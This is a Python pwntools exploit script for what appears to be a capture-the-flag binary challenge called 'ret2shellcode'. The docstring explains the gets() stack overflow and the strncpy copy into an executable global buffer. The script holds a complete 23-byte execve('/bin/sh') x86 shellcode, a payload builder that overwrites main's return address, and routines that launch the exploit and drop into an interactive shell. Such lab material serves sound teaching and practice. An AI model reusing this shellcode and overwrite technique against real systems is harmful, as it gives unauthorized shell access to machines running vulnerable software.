#!/usr/bin/env python3
"""ret2shellcode -- NX is off, so run a 23-byte execve("/bin/sh") shellcode.

Vulnerability
-------------
``gets(buf)`` overflows the stack; the same buffer is then ``strncpy``'d into
``buf2`` (a global in ``.bss``, executable because the stack/heap are RWX).

Chain
-----
1. the shellcode is placed at the beginning of the buffer;
2. ``strncpy(buf2, buf, 0x64)`` copies it into ``buf2``;
3. ``main()``'s return address is overwritten with ``buf2``.

Because ``strncpy`` copies exactly 0x64 bytes, the shellcode must be shorter
than 100 bytes -- the 23-byte one below is.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2shellcode"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)

# execve("/bin/sh", NULL, NULL)
#   xor eax, eax; push eax; push "//sh"; push "/bin"; mov ebx, esp;
#   push eax; push ebx; mov ecx, esp; xor edx, edx; mov al, 0xb; int 0x80
SHELLCODE = bytes.fromhex(
    "31c0"          # xor eax, eax
    "50"            # push eax
    "682f2f7368"    # push 0x68732f2f  ("//sh")
    "682f62696e"    # push 0x6e69622f  ("/bin")
    "89e3"          # mov ebx, esp
    "50"            # push eax
    "53"            # push ebx
    "89e1"          # mov ecx, esp
    "31d2"          # xor edx, edx
    "b00b"          # mov al, 0xb
    "cd80"          # int 0x80
)


def build_payload() -> bytes:
    body = SHELLCODE.ljust(T["offset"], b"A")
    return flat(body, p32(T["buf2"]))


def exploit(io) -> None:
    io.sendline(build_payload())
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    payload = build_payload()
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, payload)
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
